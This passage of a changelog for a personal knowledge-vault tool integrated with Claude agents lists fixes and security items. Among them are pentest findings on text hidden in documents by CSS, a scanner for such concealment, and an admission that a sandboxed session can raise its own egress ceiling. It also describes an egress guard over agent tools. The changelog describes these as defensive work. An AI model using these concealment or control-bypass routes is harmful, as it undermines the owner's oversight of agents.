### Fixed
- **Text too faint or too small to read is now flagged as hidden (pentest
  VULN-3418).** An HTML payload styled `color:#ffffdd; font-size:2.7px`
  ingested with no flag: the colour test only caught text within 0x10 of its
  ground on every channel, and the size floor was 2pt. Text now also counts
  as hidden below a 1.2:1 contrast ratio with its ground (alpha included),
  and the size floor is 3pt in every lane (HTML, email, Word, PowerPoint). The
  text-level scan applies the same rules to an inline `style=""`, reads either
  quote style, and treats a style it cannot parse as hiding instead of
  raising. Measured on 1,055 real originals: 0 new quarantines, no detection
  lost, new labels in 10 documents.
- **The weekly synthesis no longer fails on a note named after a whole
  sentence.** On 2026-10-25 the linking lane named 20 notes after sentences of
  up to 208 characters; the id limit is 180, so none could be signed and the
  run failed (rc=75). Before signing, the synthesis now shortens such an id to
  its first words plus 8 hex characters of the old id, rewrites every
  `[[old-id]]` link to it in the same run's notes, and asks the lane for ids
  of at most 80 characters. The list of notes is split on newlines only, so a
  crafted file name cannot become two entries.
- **AGENTS.md rule 2 names the ceiling a Cowork session actually reads at
  (pentest VULN-3419).** It described the signed VM clamp without saying it
  binds only `brain --role vm`; through the host broker a Cowork session
  reads at the broker entry's ceiling, so the agent reported a cap of
  `Internal` it did not have.
- **The monthly retrieval watch measures again, and `brain alerts` shows it.**
  Since August it crashed every month (it gave the comparison the `eval/qrels`
  folder instead of `eval/qrels/qrels.json`, and called `gate.py` without
  `--scorecard`) and reported each crash as "quality regressed" into `hot.md`
  only. A crash or an undecidable gate now reads ERROR, never FAIL; the baseline
  rolls forward after each PASS so vault growth cannot make it undecidable; and
  the verdict lands in `~/.brain/retrieval-watch-state.json`, which `brain
  alerts` reads (FAIL, ERROR, or no run in 35 days) and shows as a banner,
  never an untriaged line.

## [0.20.47] — 2026-10-24
### Fixed
- **The dependency audit checks the lock again.** `pip-audit` re-resolved
  `requirements.lock` with pip, which does not see the uv override that lifts
  fastembed's `pillow<13` cap, so on 0.20.46 it stopped with
  `ResolutionImpossible` and audited nothing. It now reads the pinned versions
  as written (`--disable-pip`), in CI and in `make audit`.
- **The release check accepts a wheel CI built with a newer setuptools.** The
  check that compares the PyPI wheel with the local build ignores the
  build-tool version line in `WHEEL` and that file's row in `RECORD`. Any
  other difference still stops the release.

## [0.20.46] — 2026-10-24
### Security
- **The parsers that open attachments carry no known vulnerability.** Pillow
  13.0.0 (37 advisories on 12.3.0, one a heap overflow in the FlashPix
  decoder), pypdf 6.21.2 (11 on 6.19.0), filelock 4.2.4 and certifi
  2026.10.23. The `pypdf` floor in the package metadata is now `>=6.21.2`, so
  an install moves off the vulnerable release. Pillow 13 needs Python 3.11;
  on Python 3.10 the floor stays at 12.3.0.

### Fixed
- **The hidden-text scan reads a PDF in full again on pypdf 6.21.** pypdf
  moved its internal font class, the scan failed to load it, and every PDF
  read `incomplete`. It now loads the class from either place.
- **Two writers at once no longer share one temp file.** 24 atomic writes
  used a fixed `<name>.tmp` before the rename; each now uses a unique name.
- **A pipe in the drop zone can no longer stop an ingest.** The ingest reader
  opens files without waiting, as the other safe-file readers already did.

## [0.20.45] — 2026-10-24
### Changed
- **Model work is capped machine-wide, so parallel searches no longer exhaust
  memory.** At most two processes load or run a model at once
  (`$BRAIN_MODEL_SLOTS`, default 2); a queued search waits before its rerank
  budget starts, so it never loses its rerank. Ten `brain search` processes
  at once had taken a 24 GB Mac to a forced reset; the same replay now peaks
  at 5.7 GB in total. The reranker also scores in batches of 4
  (`$BRAIN_RERANK_BATCH`), so a long-lived process such as the MCP server
  keeps 4.6 GB after 20 searches instead of 12 GB. Scores are unchanged.
- **The embedder and the reranker use 4 threads by default, not every core.**
  Measured on a 12-core Mac: the same wall time at about 40% of the CPU.
  `$BRAIN_EMBED_THREADS` and `$BRAIN_RERANK_THREADS` still override.

### Fixed
- **`brain update` no longer times out on a slow engine install.** Every
  install channel (uv, pipx, pip --user, venv wheel, editable) ran under the
  120-second bound meant for `claude plugin` calls. The 0.20.44 venv install
  took 6m39s, so the update stopped before it re-staged any workspace. The
  install now gets 30 minutes, the same bound as the workspace sync.

## [0.20.44] — 2026-10-17
### Added
- **A type-error ratchet in CI.** The `quality-ratchet` workflow now runs
  Astral's `ty` (pinned at 0.0.89) through `tools/check_types.py`. Today's
  diagnostics are recorded per file and rule in `.type-exceptions`; any new
  one fails the job, and a fall asks for a re-record. The export re-records
  the baseline on the public tree, so the public CI judges the files it has.
  No existing type error is fixed in this release.

## [0.20.43] — 2026-10-17
### Security
- **`mcp` 1.30.0 or later (CVE-2026-59951).** mcp 1.29.1 never reclaims
  Streamable HTTP stateful sessions, so memory grows without bound. The
  `[mcp]` extra's floor and the audited lockfile now require 1.30.0.
  `brain-mcp` runs over stdio and never started Streamable HTTP, so no
  install was exposed; a fresh install already resolved to 1.30.0.

### Fixed
- **The Claude Desktop doctor row counts servers, not wrappers.** Desktop
  runs each `brain-mcp` server under a helper whose command line names the
  same path, so 8 servers read "16 of 16 running process(es)". The helper is
  skipped and the row counts server(s).
- **Plugins from a local-folder marketplace no longer read stale.** Claude
  Code reads a project or local copy straight from the marketplace folder,
  and `claude plugin update` never rewrites that copy's record. The doctor
  read the old cache path from the record, so every plugin read stale after
  a release with nothing left to update. Such copies now carry the folder's
  version.
- **The pre-compact hook keeps one checkpoint marker in the handoff.** It
  appended a marker on every compaction and never removed the old ones; one
  handoff held 19 markers and no state.
- **`brain update` no longer crashes on a plugin copy for a deleted project.**
  Claude Code keeps a project-scope plugin entry after its project folder is
  gone. The doctor counted that copy as stale, and `brain update` then ran
  `claude plugin update` from the missing folder and stopped with
  `FileNotFoundError` before it re-staged anything. Such a copy is now
  ignored, and the doctor row says how many it ignored.

## [0.20.42] — 2026-10-11
### Changed
- **`brain doctor` says whether Claude Desktop runs the current Brainiac.**
  A new row compares each running `brain-mcp` server with the engine install
  time: servers started before an update still serve the old code, and the
  row says to quit and reopen Claude Desktop. The Cowork plugin-store rows
  now compare the installed skill TEXT with the bundles staged for the
  current version, so a plugin that Cowork's lagging marketplace labels with
  an older version reads current when its text matches, and a real
  difference names the skills and the steps. `brainiac-manager` missing from
  Cowork is reported as optional. The release's last step prints only the
  Desktop steps these rows ask for.

### Fixed
- **Spreadsheet tables no longer carry thousands of empty columns.** A
  sheet's used range can run far wider than its data (16,147 columns on one
  real file), and every row carried the blank columns as `|  |` padding: a
  97K-character sheet became a 9 MB note. The shared table renderer for
  xlsx, pptx and docx now drops a column that is blank in every row, as it
  already dropped blank rows. Two real files measured 2,124,686 -> 352,631
  and 1,258,807 -> 27,532 characters with identical non-empty cells. Notes
  ingested before this release keep their padding; new and changed files
  are compact.

## [0.20.41] — 2026-10-04
### Added
- An opt-in Codex Sunday synthesis adapter for hosts without Claude CLI.
  Structured proposals are locally validated, sanitized, signed, indexed and
  published; cloud export requires explicit consent and defaults to Internal.
  See `docs/operations/codex-synthesis.md` for scope and manual launchd setup.
  (Proposed in public PR #35.)

### Fixed
- **An encrypted Office file is a terminal negative, not an extraction
  error.** A rights-protected `.docx`/`.pptx`/`.xlsx` is an OLE container
  holding an `EncryptedPackage`, not a zip. Ingest now quarantines it as
  `office_encrypted` once and raises one owner-facing alert, instead of
  reporting an extraction error on every run. The OLE directory walk follows
  the DIFAT chain, so a large encrypted file is also recognised.
- **`.xlsm` workbooks ingest.** They go through the `.xlsx` handler (openpyxl
  never runs macros), the encryption check covers them, and the originals
  resolver accepts them. They used to sit in `no_handler_for_extension`.
- **Two false alerts are gone.** The corpus-invariants entry no longer
  changes its key with a live backlog count, so the weekly retro stops filing
  duplicate findings; and the search self-test warms the embedder before it
  times a query, so `trend:selftest_ms` no longer fires on a cold load.
- **Auto-PARA moves are filed before the hourly sync and never re-sign
  changed bytes.** The fold plans outside the writer lock, applies inside it,
  and moves a note only when its bytes match what the audit chain signed at
  the old path; anything else stays put and is reported. Invariants no
  longer judge a moved note at its old path.
- **The owner interview asks better questions.** The "still current?"
  question never asks about, or appends to, a `raw/` source; an orphan
  question offers the project note whose title or alias names its topic
  first; and a link option may name any note id up to 255 characters (a
  133-character id refused a whole morning sheet).
- **Supersession edge cases.** A deferred deliverable anchor consumes its
  `.supersedes` sidecar, so it cannot declare a supersession for the next
  file of that name; and the MCP broker's `unsupersede` refuses and names
  `brain unsupersede` on the host, because relatedness cannot guard an undo.
- **The Codex synthesis script runs when launchd starts it, and waits out the
  hourly sync.** As proposed it had no `__main__` entry point and exited 0
  without working; it also gave up at once on a busy writer lock. It now
  waits up to 15 minutes for the lock.

### Security
- `pyjwt` 2.15.1, `urllib3` 2.8.0 and `pypdf` 6.19.0 in both `uv.lock` and the
  hash-pinned `requirements.lock`, past the advisories `pip-audit` reported
  (23 findings in 3 packages on the old lock, 0 on the new one).

## [0.20.40] — 2026-09-26
### Fixed
- **The interview stops asking about its own notes.** A tension or decision
  row whose target or evidence was an owner-interview note quoted the owner's
  earlier answer back at him. The detectors no longer mint such rows, and
  every open one is closed on the next run. (Added after the release: the
  line was missing from the 0.20.40 notes.)
- **`brain interview` asks questions again.** The nightly interview asked
  nothing from 2026-09-23 on: the stale-note finder sampled 10 notes and
  found 9 undated ones, which it skips, and the orphan finder spent its
  three-question budget on the first three notes with nowhere to link. Stale
  now samples 60, and orphans count questions and searches separately. A dry
  run on the reference vault asks 3 questions where it asked 0.
- **A linked picture no longer quarantines a whole `.pptx`.** `python-pptx`
  raises `ValueError` for a picture linked to an external file, and the
  handler caught only `AttributeError`, so one linked shape quarantined a real
  8-slide deck four nights running. The read now sits inside the per-picture
  guard.
- **`brain update` updates every project copy of a plugin, and a stopped
  update fails the deploy.** A plugin installed at project scope has one
  registry entry per project; `brain doctor` read only the first and
  `brain update` ran `claude plugin update` at user scope, which fails when no
  user-scope copy exists. That stop happened before the workspaces were
  re-staged, and the release deploy phase passed anyway because a stopped
  update writes no before/after table (v0.20.39 left both workspaces on
  0.20.38). The doctor now judges every copy and lists the stale ones, the
  update runs once per stale copy from its project folder, and a report with
  no before/after table fails the phase.
### Changed
- **Documentation overhaul (2026-09-26).** `README.md` is a front door again
  (what, why, one install path per surface, first search, update, where next)
  with absolute links so the PyPI page renders them; `docs/README.md` maps every
  shipped document by kind (how-to, reference, explanation, walk-through);
  `docs/install/README.md` is numbered steps per platform, with the explanation
  moved to `docs/install/new-owner.md`. Fact fixes across the install set:
  `CLAUDE.md` imports `AGENTS-core.md`, the maintenance task is named by its
  label, the Chat tab wires through `brain connect` or the `.mcpb`, seven links
  to files the public export drops are gone, and `CONTRIBUTING.md` carries the
  measured test count and a docs-with-the-change rule. The plugin manifests and
  the marketplace carry short, current descriptions plus `homepage` and
  `repository`; each plugin folder has a README that lists what it runs, sends
  and fetches; `/brainiac-health` resolves its script through
  `${CLAUDE_SKILL_DIR}` so it works from a plugin install; `pyproject.toml`
  carries project URLs. Two closed-stacks s07 walk records under
  `docs/operations/` (the owner-run protocol and its relayed transcript) no
  longer ship in the public export; the cutover-and-reversal runbook that
  `brain doctor` cites still does.

## [0.20.39] — 2026-09-23
### Added
- **A new version can retire the old one without a Mac terminal (SUP-01).**
  Beside a file in `vault/inbox/_deliverables/<project>/`, a
  `<filename>.supersedes` sidecar names the old note id(s); a dropped `.md` may
  carry `replaces:` instead. The ingest applies the same audited `supersede`
  after payload and anchor land. The broker gains `supersede` and
  `unsupersede` tools, and `capture` honours `replaces:`. Over the broker the
  link is applied only when the vault itself relates the two notes; any other
  pair becomes an owner proposal (`{applied: false, proposed: true}`), so an
  injected session cannot retire unrelated notes. A declaration that cannot be
  applied never fails the ingest: it is reported as
  `supersede_declared_failed` in the maintain results, `brain alerts`, the
  exceptions page, and a new corpus invariant of that name.

### Fixed
- **A format-4 index upgrades in place instead of rebuilding.** 0.20.38 moved
  the index to format 5, so the first `brain sync` on that release rebuilt the
  whole index, which takes hours on a large vault. `sync` now adds the new
  column, fills it from every unchanged note and stamps format 5 — about 35 s
  on the reference vault. Only an index older than format 4 still rebuilds.

### Removed
- **The Chief of Staff (COS) email assistant is no longer in the public
  package** (ADR 0013). The wheel, the sdist, the plugins and the skill mirrors
  carry no `cos-*` verb, `tools/cos_*` tool, COS skill or COS nightly routine.
  The second brain itself is unchanged. If a 0.20.38 install used a `cos-*`
  verb or a COS scheduled job, that keeps working only until the install
  upgrades; after the upgrade those verbs are gone and the jobs fail.
  The scheduled brief and weekly synthesis skip their COS step with one log
  line instead of failing. The release refuses any build that still carries
  COS code.

## [0.20.38] — 2026-09-11
### Changed
- **A document carrying a top-tier keyword now enters at that tier on every
  intake route, not only email** (owner ruling 2026-09-11). A drop-zone,
  deliverable or transcript source whose text contains an overlay ring term
  mapped to MNPI is admitted at MNPI, even when its body is too short for the
  similarity legs. On the drop zone the note records
  `classification_guard_leg: overlay_keyword` and the term; on the transcript
  route the signed write reason does. Only top-tier rows raise: applying the
  whole ring would have moved 648 of 1,019 Internal sources on the reference
  vault to Restricted and out of the Cowork VM's reach. An unreadable ring is
  `unavailable` on the guarded routes and fails closed to MNPI on the
  transcript route, which has no guard to report it.

### Fixed
- **`brain grep` no longer answers with retired versions.** It scanned every
  note, so one email filed eleven times answered as eleven rows — measured
  2026-09-11 on the reference vault, 10 of 11 were retired copies, and no
  field on the row said so. grep now uses the same retired rule as `search`
  and `recent`, takes `--include-retired` (CLI and MCP), and every row
  carries `is_latest_version`.
- **The nightly version-chain and dedup folds reindex once per run, not once
  per link.** Each `supersede` ended with a sync that walks the whole vault
  (~26s on a 5,638-note vault, measured 2026-09-10), so a family of N versions
  cost the hourly run N-1 full scans. Both folds now write through
  `SupersedeBatch`: one writer lock from the first link, one reconcile on every
  exit, and no lock or sync at all on a run with nothing to write.

### Security
- **A host hit now says when its bytes are not the signed ones** (VULN-3387
  follow-up, A-14). The pentest team re-tested the fix and found that a note
  edited on disk outside the audited write path — body changed, tier
  untouched — is still served to the HOST role after `brain sync` and
  `brain sync --publish`. That is the design: the Markdown file is the truth
  and the index a cache the owner's editor feeds, and the VM copy already
  withholds the note. What was missing was the hit saying so: `doctor` and
  `verify-audit` reported the drift, the row did not. The egress chokepoint
  now stamps `drift: unexplained` (or `explained`, once the owner triaged
  exactly those bytes) on every surfaced note whose current bytes differ from
  the last hash the chain signed. Negative-only: an absent field is not an
  assurance (A-12), and nothing here changes what is served or withheld.

## [0.20.37] — 2026-09-08
### Added
- **The owner can see what he is being asked to judge, and answer it in
  writing** (SHEET-01, FEEDBACK-01). The nightly now renders a morning sheet
  of the threads it judged, at ONE address that never changes, with a morning
  nudge and a 07:00 read-back job that consumes the owner's marks. The sheet
  explains its own words instead of assuming the reader knows the taxonomy,
  and it states what actually reached the vault — the thread body and its
  attached files counted apart, because a thread whose text is signed and
  whose attachment bytes are not is not "in the vault".
- **`brain cos-feedback` — one record, two kinds of ruling.** A rule the
  porter must obey and a mark on one thread are different things, and are now
  stored as different things. The record is FROZEN before anything reads it,
  so a night cannot judge against a file that same night is still writing, and
  the run reads it back rather than assuming it applied.
- **The threads the porter can never read get their own list.** A thread whose
  body no server will return was never archived, drafted or decided, and it
  had no surface of its own — it simply stayed in the Inbox. It is now a named
  finding with its own list, per the owner's 2026-09-06 ruling that he clears
  them by hand.
- **A Claude-artifact "Bundled Page" export now ingests its document instead of
  its loader.** The outer file carries about 70 characters of readable text —
  "This page requires JavaScript to display" — so ingest quarantined it as
  empty. The real document is a JSON-encoded HTML string in the file's
  `<script type="__bundler/template">` block. Measured on a live vault: 70
  characters became 31,945. Nothing is decompressed or executed; the inner
  document goes through the same reader, the same concealment walk and the
  same coverage ledger as any other document.

### Fixed
- **A night no longer dies at the door.** A closed door now says WHY and gets
  a second try; the door bar is 900s so an owner-launched night can start; the
  scheduled night stops pinning a bar the script just lowered; a degraded page
  is re-armed before the mutation lane is given up; and a token phase or
  writer-lock contention is waited out rather than treated as death.
- **A mutation issued from a closing window is no longer lost.** The rescue
  reaches sibling windows, not only the opener, and carries the payload the
  mail server actually sends. A mutation is shared when it is MADE now, not
  when the window dies.
- **A thread keeps ONE draft, and it is the newest one.** The discard lane
  reads every ledger, deletes cross-run losers, works against an exact
  run-bound item manifest, and stops trusting the mail server's save-time
  timestamp.
- **Five run-validity checks stopped failing valid nights** (E1, E6, E9, E10,
  aged-read). A proposal was reported as an archive; the read lane's host
  checks reported the night's verdict rather than the read lane's; a chunk's
  prompt restated the night's row count rather than its own.
- **One bad row no longer costs the night.** Someone else's category label, a
  dropped verdict, a broker enrichment failure and an attachment-heavy thread
  each used to end a run. Each now warns and continues, under an extraction
  cap and a per-row guard.
- **A refused read is asked again, and what it answered is recorded.** Sealed
  mail is no longer reported as a failed read; a refused body records WHAT the
  item is, not only how the fetch went; the re-scan asks the page again instead
  of re-reading its own answer; and the fallback shape records how much it
  returned.
- **Attachments are fetched in size-bounded batches**, not one call per night,
  and an attached email is recorded as a terminal residual rather than a fetch
  retried forever.
- **Grounding survives daytime CPU load**, spends its budget once instead of on
  two cold loads, and an ungrounded night ships the context it managed to fetch
  rather than nothing. A read thread never archives with its substance
  unvaulted.
- **The nightly pins its interpreter and refuses a degraded embedder**, reads
  the freshest token in the ring rather than one request's, and stops pinning
  `BRAIN_INDEX_DIR` — one index per vault.
- **A vault that stopped checking no longer reports "nothing needs you".**
  The sheet heartbeat reports its own age rather than its threshold, and the
  staging-divergence finding is no longer hidden by its own key.
- **`install-cos-jobs.sh` refuses an unset `BRAIN_VAULT` (exit 2) instead of
  inventing one.** With it unset the script fell through to a default path,
  CREATED that directory, and rendered all three launchd jobs against it —
  silently rewriting a working nightly away from the live vault. Nothing failed
  and nothing warned, because launchd keeps serving the loaded job from memory.
- **The weekly synthesis stopped skipping every vault.** `brain
  provision-local` writes ONE `--workspace` value into both the host row and
  the cowork-vm row of the registry, and a Cowork workspace never holds an
  unpacked `.claude/skills/` directory — its skills go through Cowork's own
  Save-skill flow. So from 2026-08-31 the synthesis logged "no kb-curator
  skill" for every vault and reported the run complete. It now looks in the
  registered workspace first, then beside the vault, and skips only when
  neither has the skill. The two concepts sharing one registry field is the
  underlying defect and is written up in
  `docs/operations/synthesis-workspace-lookup.md`.
- **The extract-retry lane no longer multiplies its own output.** The attempt
  bound was keyed on the file's BYTES but the target list was built per PATH,
  so a retry copy that failed extraction again was re-quarantined under a new
  name and became a second target. Measured on a live vault: 2 documents
  became 16 files in three nights, doubling nightly. The target is the bytes
  now.
- **Two COS findings reached the owner as `untriaged:`** — "problems nobody
  has looked at yet" — for conditions two owner rulings had already settled.
  `cos-unreadable-threads:*` and `cos-attachment-withheld:*` are declared
  BANNER in the remediation registry.

### Changed
- **A thread with no action for the owner is archived at every priority, P0
  included** (owner ruling 2026-09-04, retiring the P0 exemption). Six code
  sites carried the old rule; all six now route through one function. Until
  this landed, every P0 archive was silently dropped on the scheduled night.
- **No action means archive at P1/P2/P3, over act and read at any tier**
  (owner ruling 2026-09-01), and the nightly window widens to 90 days.
- **A draft alone no longer holds a thread in the Inbox** (`archive_over_draft`).
- **Reading a `never` category is no longer the same as ingesting it**, and the
  taxonomy overrides the model on a `never` row it can now read.
- **The nightly draft cap rises to 30**, stated once instead of restated in
  four places.
- **The drafting job gets its own model call**, so the nightly has three model
  legs, and its silence is now visible (DRAFT-01).
- **The judgment prompt carries the host facts its rules grade** (JUDGE-03),
  and the judge reads the owner's note on every row rather than once.
- **Ingestion is its own question**, and a stale act thread leaves by itself.
- **Dependencies refreshed and `uv.lock` added**; `F401` is enforced again and
  a ruff ignore rule that suppressed nothing was removed; twenty ratchet
  waivers were dropped and the eight that remain have a real reader. The test
  suite no longer starts a live embedder.
- **The VM egress ceiling is a recorded preference, not a boundary** (A-13).
  0.20.31 said the signed ceiling came "from a source the VM cannot forge".
  It does not: the pinned anchor it verifies against sits in the staging dir
  on the mount, which the sandbox can write, so a session can mint its own
  key and raise its own clamp (Codex Security `2daadd6f`, reproduced
  2026-09-05). The claim is withdrawn in the module docstring, the bootstrap
  comment and `docs/security-acceptances.md` A-13, and a test pins the limit.
  Nothing surfaces through it: the vault and the snapshot are off the mount
  since A-05, so the role=vm CLI has no note body to read at any ceiling.
- **The Chat-tab MCP bundle no longer calls itself read-only.** The `.mcpb`
  manifest and `docs/harness-wiring.md` still said "read verbs only" after
  the `capture` tool shipped in 0.20.32; they now name the one quasi-write
  and the lane it goes through (draft → drain, `duplicate-id` refused).

## [0.20.36] — 2026-09-04
### Fixed
- **The re-ruling worked and the REPORT lied.** `verify-audit
  --rerule-legacy-pins --yes` derived both its exit code and its `--json`
  payload from a snapshot taken BEFORE the write, so a run that cleared every
  finding still exited 1 and printed the unexplained count it had itself just
  cleared — and `--json`, which discards the text report, showed no sign that
  anything had been re-ruled. CI and `brain doctor` read exactly those two
  surfaces. The command now RE-MEASURES after a write (only after a write: the
  report-only path must never hide live drift) and carries the re-ruling report
  in the payload as `rerule`.
- **The disposition file was written in place.** It is the only record of the
  owner's drift rulings — 108 of them on the reference vault — and
  `load_drift_dispositions` fails CLOSED on a file it cannot parse, so a write
  killed mid-flight would have read as zero rulings and turned every explained
  finding back into an unexplained one. All three writers now stage into a
  sibling temp file and `os.replace` over the target.
- **`brain doctor` named only the re-ruling shortcut whenever ANY legacy pin
  existed**, dropping the triage instruction that covers fresh drift. On a
  vault with 3 legacy pins and 40 real ones, the suggested command cleared 3
  and the row still reported 40 with no next step. It now names both when the
  shortcut cannot clear everything.

  Found by the cloud review of `618bb1ff`, 2026-09-04.

### Changed
- **The M-7 re-ruling queue had nothing that could write to it.**
  `mark_legacy_hash_convention` stamps every pre-2026-09-02 drift disposition
  `text (legacy, unverifiable)`, refuses it as an explanation, and says "the
  notes they covered surface as unexplained until re-ruled". Nothing in the
  engine, `tools/` or `scripts/` had ever written the disposition file at all,
  so there was no re-ruling step: on the reference vault the stamp turned 108
  standing owner rulings into 97 unexplained drift findings and a stale
  `brain doctor` row that no command could clear. `brain verify-audit
  --rerule-legacy-pins` is that missing writer — it lists the refused pins,
  and only with `--yes` re-records them.
  **What makes it safe is the refusal marker itself.** A record reaches
  `needs_reruling_text_hash_convention` only when its pin already matched on
  path, issue AND the observed hash — and after M-7 that observed hash is the
  note's RAW BYTES. So the equality IS the byte anchor the stamp's own
  docstring said did not exist: the ruled-on text hash equals today's byte
  hash, which means today's file carries no carriage return, and a CR-only
  edit after signing changes the byte hash and never reaches the queue. The
  hashes are therefore never re-keyed; only the `convention` flag is dropped,
  and `reruled_from` keeps the history. The residual is stated rather than
  hidden: an edit that only REMOVES carriage returns produces the same
  equality, which is why re-ruling is an owner act with an explicit `--yes`
  and is never called by a fold.
  Measured on the reference vault: 97 unexplained -> **2**, and the two left
  are `raw/2026-07-11-de-galpify-map.md` and
  `raw/2026-07-11-originals-migration-map.md` — the only two of the 41
  in-place edits whose bytes differ from their normalised text form, so their
  refusal is correct and they stay on the queue. The write is keyed on the
  same `(path, issue, hash)` triple `_candidate_disposition` matches, not on
  the path: a first cut keyed by path re-ruled a SHADOWED duplicate pin that
  `load_drift_dispositions` (which keys by path, last wins) never consults and
  that never reached the queue — 95 queued paths, 96 records written.
- **MED-10: the concealment verdict reaches a reader.** Ingest has recorded
  hidden text in a note's `injection_assessment.*` frontmatter since
  M-3; nothing that returns a note to a person or an agent said a word about
  it, so the finding died in the ingest record. `search`, `dossier`, `get`,
  `grep`, `recent` and `bases-query` now each carry a `concealment` field on
  every row, on the CLI and the MCP leg alike — `hidden:<n>`, `clean`, one of
  six scan-state words, or `unknown`. **`unknown` is never `clean`**: it means
  nobody looked, which is true of every note written before detection existed.
  The human renders print a warning line for `hidden:<n>` only; the JSON
  always carries the raw value. **The surface count was re-measured first**
  (`_evidence/security-followup/s05c-surface-inventory.txt`) and both prior
  numbers were wrong: the design note's six, and a grep-derived two. There are
  THREE Hit builders, and the primary search path is not one a `Hit(` grep can
  find — `search_finalization.materialize_hits` builds through an injected
  `hit_factory` bound 144 lines away in another file, so scoping the work to
  the two literal sites would have stamped the dossier probe and the graph
  hydration and missed ordinary `brain search`. Storage is one nullable
  `notes.concealment` column INSIDE `_create_schema`, because `rebuild` swaps
  a freshly built database file into place and destroys anything created
  outside it; **`SCHEMA_VERSION` is unchanged at 4** — a bump would force a
  full re-index and re-embed of every registered vault — and an index that
  predates the column is migrated by an idempotent `ALTER TABLE ADD COLUMN`,
  with a read-only VM snapshot degrading to `unknown` rather than raising.
  Emitting the field at every tier is a decision, not an inheritance: the
  egress gate filters rows and never strips fields, and the value is a closed
  vocabulary plus a count about a row the caller may already read. Detection
  stays FORWARD-ONLY and no backfill was built.
  **`clean` is NOT a provenance claim, and that is a ruling, not an
  oversight.** The verdict is projected from the file on disk and nothing
  verifies the bytes were signed, so `clean` means "the frontmatter said so".
  An audit-chain gate was built and withdrawn: four adversarial-review rounds
  found four ways past it, the last two being `brain rebuild` (no audit facts,
  and `sync` escalates into it on a schema or embed-model change) and an
  unreadable `audit.jsonl` (which made the gate inert, and inert here means
  granting the assurance). `hidden:<n>` — the value that protects a reader —
  never depended on the chain.
  (`_evidence/security-followup/s05c-rebuild-proof.txt`)
- **MED-11: the CSS bypasses close, and the concealment coverage ledger stops
  lying in three ways.** The item named four handler-side CSS bypasses;
  measuring first (`_evidence/security-followup/s05d-css-probe.txt`) showed
  three of them — `display:none`, `visibility:hidden`, off-canvas
  `text-indent` — were already detected on the handler path, and only
  `clip`/`clip-path` was open. Five clip shapes now resolve in
  `concealment_html._undisplayed`, reusing `hidden_display_none` rather than
  inventing a marker family; seven ordinary clipping shapes stay silent.
  `text-indent` in PERCENTAGE units is a stated gap (it needs layout) and is
  pinned as one. Four coverage defects a round-6 adversarial review left
  visible are closed with it. **Occurrence-aware accounting:**
  `Admitted.uninspected` tested containment, so one inspected occurrence of a
  text satisfied an identical occurrence the walker never saw — a DOCX
  carrying its payload twice read `full` with zero concealed runs. It is a
  cursor over the walker's report now, and a renderer that legitimately
  repeats text DECLARES it (`Admitted.repeat`, used by `html.py` for the
  `<title>`). The `BRAIN_CONCEALMENT_ATTEST_FULL` switch that withheld the
  grant meanwhile is deleted. **Provenance:** `Admitted.watch` returned a
  bare `list.append`, so a handler wired from its RENDERER satisfied its own
  coverage check with its own output and failed OPEN; the sink records the
  calling module and `COVERED_SOURCES` declares each walker's, so the
  miswiring names itself. **The `unknown` bucket splits three ways** —
  `uncovered` (a known population: no walker for that source), `uninspected`
  and `unaccounted` (a COVERED lane failed), the last two in
  `REGRESSION_BUCKETS`, each printing the `grep` that lists the notes.
  **Gap 5 closes:** the PDF visitor decodes glyph-coded operands through the
  page's own fonts, the way pypdf's extractor does. Measured on the reference
  corpus, three PDFs that failed round 6 went 2/8/10 short pages to 0/0/0,
  and the `/Encoding /Differences` fixture that could only be MARKED now
  convicts. Word TOC hyperlinks and PPTX `a:fld` slide numbers close
  generically, by walking `w:r`/`a:t` descendants instead of branching on the
  container. The catch census derives its file list from PARTICIPATION now
  (the ledger's data flow, read off the AST) rather than the word
  "concealment", which is what had left `tables.py` outside it.
  **And a fourth divergence, found by measuring the residue rather than
  reading the diff:** round 6's three were all the walker reading LESS than
  the note carried; 8 reference-corpus DOCX had the opposite — a Word content
  control (`w:sdt`) whose text `paragraph.text` (and so `cell.text`) drops
  while the walk reads it, which lost that text from the note AND split the
  admitted paragraph inside the walker's report so the cursor scored a correct
  walk as a shortfall. Both halves of `docx.py` read the element that HOLDS
  text now, the same rule `docx_runs` uses, so they cannot disagree by
  construction. Whole-corpus coverage went **384 of 541 documents (71.0%) to
  530 of 542 (97.8%)**, with `.docx` at 189 of 189; over-fire stayed at
  **0.00%** per-document and per-block across 540 documents. The 12 remaining
  are honest: 9 `uncovered` sources that have no walker at all (OCR lanes,
  `email:body_plain`) and 3 PDFs whose stamped agency reference sits in a font
  the decode ceiling names.
- **M-5: the vendor posture register is retired, superseded by A-01.**
  `docs/harness-allowlist.json` said all three AI harnesses were unverified
  PENDING and should run only against a projected workspace; practice (the
  owner's 2026-08-17 ruling, A-01) is the full vault for all three, so the
  register never agreed with practice. `egress.is_allowed()` (its only
  reader) and `tests/test_harness_allowlist.py` are removed;
  `docs/harness-allowlist.json` is marked `retired: true` and
  `docs/operations/egress-provider-posture.md` §4 carries a banner pointing
  at `docs/security-acceptances.md` A-01. `docs/security-acceptances.md` also
  gains a "Closed 2026-09" index of every finding this plan closed, and
  A-10/A-11 for the two remaining accepted risks (a plaintext backup's
  missing-manifest restore, and the unbounded double `.xlsx` expansion).
- **M-2: the outbound term guard covers every door and fails CLOSED.** The
  SEC-07 `PreToolUse` guard watched `WebSearch|WebFetch` — two doors, while the
  repo-local settings allowed `Bash(python3 *)` with no prompt, so the cheapest
  bypass was a shell command. The matcher is now
  `WebSearch|WebFetch|Bash|PowerShell|Write|Edit|NotebookEdit|Read|Grep|Glob|mcp__.*`, and the script reads the text
  that actually leaves PER TOOL (`command`, `content`, `old_string`/`new_string`,
  `query`/`url`/`prompt`, and the whole JSON arguments for anything else) rather
  than the whole tool input — reading the whole input would refuse every edit of
  a vault note whose FILENAME is a codename, and an over-refusing guard is
  switched off within a day. `--strict` (an empty decoder ring is itself a
  refusal) is passed to the WEB tools only, so a vault whose ring has not filled
  yet loses a search and not its own shell. A `check-egress` that RUNS and fails
  now blocks with its reason printed; only exit 6 used to, and every other
  failure ALLOWED — a guard an attacker only had to break.

  **It keys on the DESTINATION, not the tool name, and there is no tests
  exemption.** The first cut of this widening did both the other way and both
  were wrong. Keying on the tool refused `brain search "<codename>"`, a `grep`
  over the vault and a vault note that mentions a term — measured exit 2 on all
  three, the three most ordinary things anyone does with this vault, and an
  over-refusing guard is uninstalled the same day. A call is checked now only
  when its destination is off this host: always for the web tools and every
  `mcp__*`; for `Bash` when the command names an outbound program or carries a
  URL; for a write when the target is outside the working tree and outside
